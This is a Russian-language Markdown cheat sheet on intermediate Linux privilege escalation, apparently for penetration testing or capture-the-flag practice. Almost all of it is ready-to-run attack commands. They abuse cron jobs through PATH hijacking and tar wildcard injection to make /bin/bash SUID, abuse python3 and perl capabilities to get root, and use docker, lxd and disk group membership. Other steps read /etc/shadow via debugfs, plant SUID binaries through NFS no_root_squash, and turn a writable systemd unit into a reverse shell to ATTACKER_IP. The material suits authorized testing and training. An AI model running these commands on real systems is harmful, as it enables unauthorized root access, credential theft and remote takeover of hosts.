# Medium 04: Эскалация привилегий Linux — средний уровень

## Философия
На medium-уровне простого `sudo -l` часто недостаточно — нужно проверить менее очевидные механизмы: cron-задания, capabilities, группы, права на записываемые скрипты.

---

## 1. Cron-задания с уязвимой конфигурацией

```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/
```
**Проверяем три сценария:**
```bash
# 1. Скрипт запускается от root и доступен на запись
ls -la /path/to/cron_script.sh

# 2. Скрипт вызывает бинарник без полного пути
cat /path/to/cron_script.sh | grep -v "^#"
# если видишь "service restart" вместо "/usr/sbin/service restart" — PATH hijacking возможен

# 3. Wildcard-инъекция в tar/rsync
cat /path/to/cron_script.sh
# если видишь "tar czf backup.tar.gz *" — уязвимо к wildcard injection
```

**PATH hijacking:**
```bash
echo -e '#!/bin/bash\nchmod +s /bin/bash' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
# ждём следующего запуска cron
```

**Wildcard injection (tar):**
```bash
cd /var/backup_dir
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
echo 'chmod +s /bin/bash' > shell.sh
chmod +x shell.sh
# ждём запуска: tar czf backup.tar.gz * подхватит эти "файлы" как флаги
```

---

## 2. Linux Capabilities

```bash
getcap -r / 2>/dev/null
```
**Частые находки:**
```
/usr/bin/python3 = cap_setuid+ep
```
```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
```
/usr/bin/perl = cap_setuid+ep
```
```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
```

---

## 3. Опасные группы

```bash
groups
id
```
**docker (равносильно root):**
```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```
**lxd/lxc:**
```bash
lxc init ubuntu:18.04 privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```
**disk (прямой доступ к устройствам):**
```bash
debugfs /dev/sda1
debugfs: cat /etc/shadow
```

---

## 4. NFS с no_root_squash

```bash
cat /etc/exports    # на NFS-сервере, если доступно для просмотра
```
Если найдена шара с `no_root_squash`:
```bash
# На атакующей машине
mkdir /tmp/nfs && mount -t nfs TARGET_IP:/share /tmp/nfs
cp /bin/bash /tmp/nfs/bash
chmod +xs /tmp/nfs/bash
# На целевой машине через shell
/share/bash -p
```

---

## 5. Уязвимое ядро (проверка перед использованием)

```bash
uname -a
searchsploit linux kernel $(uname -r)
```
Используем только если остальные варианты исчерпаны — риск нестабильности системы.

---

## 6. Записываемые systemd-юниты

```bash
find / -writable -name "*.service" 2>/dev/null
systemctl list-units --type=service | grep running
```
Если найден записываемый `.service`-файл для сервиса, запускаемого от root:
```ini
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```
```bash
systemctl daemon-reload
systemctl restart <service_name>
```

---

## Чек-лист medium-уровня по Linux PrivEsc
```
1. sudo -l и SUID уже проверены и не дали результата
2. cron: writable-скрипты, PATH hijacking, wildcard injection
3. getcap -r / → capabilities
4. groups → docker/lxd/disk
5. Проверка NFS-шар на no_root_squash
6. Записываемые systemd unit-файлы
7. Только в последнюю очередь — kernel exploit
```
